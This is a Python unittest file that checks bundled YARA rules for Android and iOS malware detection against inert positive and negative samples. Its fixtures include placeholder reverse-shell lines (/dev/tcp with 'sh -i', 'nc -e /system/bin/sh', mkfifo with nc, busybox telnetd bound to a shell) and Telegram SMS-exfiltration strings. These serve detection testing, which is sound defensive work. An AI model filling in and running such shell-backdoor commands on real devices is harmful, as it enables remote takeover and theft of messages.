"""Bundled YARA rules: they compile without warnings, each rule hits its sample and nothing else.

Samples are built here from inert strings (class names, tool names, placeholder text). The shell
samples are deliberately non-functional (no host, no port) and are never executed."""
import os
import shutil
import struct
import subprocess
import unittest
import zipfile

import helpers
import fixtures as F

YARA = shutil.which("yara")
ELF = b"\x7fELF\x02\x01\x01" + b"\0" * 57
MACHO = struct.pack("<I", 0xFEEDFACF) + b"\0" * 28


def _stored_zip(path, name, data):
    with zipfile.ZipFile(path, "w", zipfile.ZIP_STORED) as z:
        z.writestr(name, data)


POSITIVE = {
    "msf.dex": (F.dex(["Lcom/metasploit/stage/Payload;"]), {"MFA_CRIT_Metasploit_Android_Stage"}),
    "ahmyth.dex": (F.dex(["Lahmyth/mine/king/ahmyth/MainService;"]), {"MFA_CRIT_AhMyth_RAT"}),
    "l3mon.dex": (F.dex(["Lcom/etechd/l3mon/MainService;"]), {"MFA_HIGH_L3MON_RAT"}),
    "androrat.dex": (F.dex(["Lmy/app/client/ProcessCommand;"]), {"MFA_HIGH_AndroRAT"}),
    "frida.so": (ELF + b"frida-gadget\0gum-js-loop\0", {"MFA_HIGH_Frida_Native"}),
    "frida.dylib": (MACHO + b"frida-agent\0frida:rpc\0", {"MFA_HIGH_Frida_Native"}),
    "lspatch.dex": (F.dex(["Lorg/lsposed/lspatch/loader/LSPApplication;"]), {"MFA_HIGH_LSPatch_Loader"}),
    "xposed.dex": (F.dex(["Lde/robv/android/xposed/IXposedHookLoadPackage;"]), {"MFA_MED_Xposed_Module"}),
    "a11y.dex": (F.dex(["settings put secure enabled_accessibility_services %s"]), {"MFA_HIGH_Android_SelfEnable_Accessibility"}),
    "tg_sms.dex": (F.dex(["https://api.telegram.org/bot%s/sendMessage", "content://sms/inbox", "getMessageBody"]),
                   {"MFA_HIGH_Android_Telegram_SMS_Exfil"}),
    "discord.dex": (F.dex(["https://discord.com/api/webhooks/123456789012345678/PLACEHOLDER"]), {"MFA_MED_Android_Discord_Webhook"}),
    "hide_admin.dex": (F.dex(["setComponentEnabledSetting", "Landroid/app/admin/DevicePolicyManager;", "wipeData", "lockNow"]),
                       {"MFA_MED_Android_Hide_Icon_And_Admin"}),
    # placeholder text in the shape of shell backdoors: no host or port, never run
    "devtcp.sh": (b"exec 5<>/dev/tcp/HOST/PORT\nsh -i <&5 >&5\n", {"MFA_HIGH_Shell_Backdoor_Script"}),
    "nc.sh": (b"nc -e /system/bin/sh\n", {"MFA_HIGH_Shell_Backdoor_Script"}),
    "fifo.sh": (b"mkfifo PLACEHOLDER_FIFO; nc PLACEHOLDER\n", {"MFA_HIGH_Shell_Backdoor_Script"}),
    "telnetd.sh": (b"busybox telnetd PLACEHOLDER -l /system/bin/sh\n", {"MFA_HIGH_Shell_Backdoor_Script"}),
    "bbnc.sh": (b"busybox nc PLACEHOLDER -e PLACEHOLDER\n", {"MFA_HIGH_Shell_Backdoor_Script"}),
    "mettle.so": (ELF + b"mettle\0stdapi_fs_ls\0core_channel_open\0", {"MFA_HIGH_Meterpreter_Native"}),
    "exploit.so": (ELF + b"dirtypipe\0", {"MFA_MED_Android_Root_Exploit_Strings"}),
    "roottool.so": (ELF + b"magiskpolicy\0magiskd\0", {"MFA_MED_Android_Root_Tooling"}),
    "packer.so": (ELF + b"libjiagu.so\0", {"MFA_LOW_Android_Packer_Native"}),
    "jb.macho": (MACHO + b"/var/jb/usr/lib\0jailbreakd\0", {"MFA_HIGH_iOS_Jailbreak_Binary"}),
    "jb.plist": (b"<string>/var/jb/</string><string>/Applications/Sileo.app</string>", {"MFA_MED_iOS_Jailbreak_Artifacts_Text"}),
}
NEGATIVE = {
    "androrat_partial.dex": F.dex(["Lmy/app/client/Other;"]),
    "tg_only.dex": F.dex(["https://api.telegram.org/bot%s/sendMessage"]),
    "frida_one.so": ELF + b"frida-server\0",
    "java.class": b"\xca\xfe\xba\xbe\x00\x00\x00\x34" + b"frida-gadget\0gum-js-loop\0",
    "benign.sh": b"#!/bin/sh\necho hello\nsh -i\n",
    "note.txt": b"the path /var/jb/ is mentioned once\n",
    "msf.txt": b"Lcom/metasploit/stage/Payload; in a text file\n",
    "a11y.sh": b"settings put secure enabled_accessibility_services x\n",
    "apatchy.so": ELF + b"apatchy kernelsu\0",
}


@unittest.skipUnless(YARA, "yara is not installed")
class YaraRuleTests(helpers.TempCase):
    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.dir = os.path.join(cls.tmp, "samples")
        os.makedirs(cls.dir)
        for name, (data, _) in POSITIVE.items():
            with open(os.path.join(cls.dir, name), "wb") as fh:
                fh.write(data)
        _stored_zip(os.path.join(cls.dir, "msf.zip"), "x.bin", b"Lcom/metasploit/stage/MainService;")
        for name, data in NEGATIVE.items():
            with open(os.path.join(cls.dir, name), "wb") as fh:
                fh.write(data)
        p = subprocess.run([YARA, "-r", helpers.RULES, cls.dir], stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                           universal_newlines=True, timeout=120)
        cls.rc, cls.err = p.returncode, p.stderr
        cls.hits = {}
        for line in p.stdout.splitlines():
            rule, _, path = line.partition(" ")
            cls.hits.setdefault(os.path.basename(path), set()).add(rule)

    def test_compiles_without_warnings(self):
        self.assertEqual(self.rc, 0, self.err)
        ver = subprocess.run([YARA, "--version"], stdout=subprocess.PIPE, universal_newlines=True).stdout.strip()
        nums = tuple(int(x) for x in ver.split(".")[:2] if x.isdigit())
        if nums >= (4, 3):   # older releases rate string atoms differently and may warn about speed
            self.assertEqual(self.err.strip(), "")
        self.assertNotIn("error", self.err.lower())

    def test_positive_samples(self):
        for name, (_, want) in POSITIVE.items():
            with self.subTest(sample=name):
                self.assertEqual(self.hits.get(name, set()), want)
        self.assertEqual(self.hits.get("msf.zip"), {"MFA_CRIT_Metasploit_Android_Stage"})

    def test_negative_samples(self):
        for name in NEGATIVE:
            with self.subTest(sample=name):
                self.assertEqual(self.hits.get(name, set()), set())

    def test_every_rule_has_meta_and_severity_prefix(self):
        import re
        with open(helpers.RULES, encoding="utf-8") as fh:
            text = fh.read()
        rules = re.findall(r"^rule (\w+)", text, re.M)
        self.assertGreater(len(rules), 15)
        for r in rules:
            self.assertRegex(r, r"^MFA_(CRIT|HIGH|MED|LOW|INFO)_")
        self.assertEqual(text.count("fp = "), len(rules))
        tested = {x for _, want in POSITIVE.values() for x in want}
        self.assertEqual(set(rules) - tested, set(), "rules without a test sample")


if __name__ == "__main__":
    unittest.main()
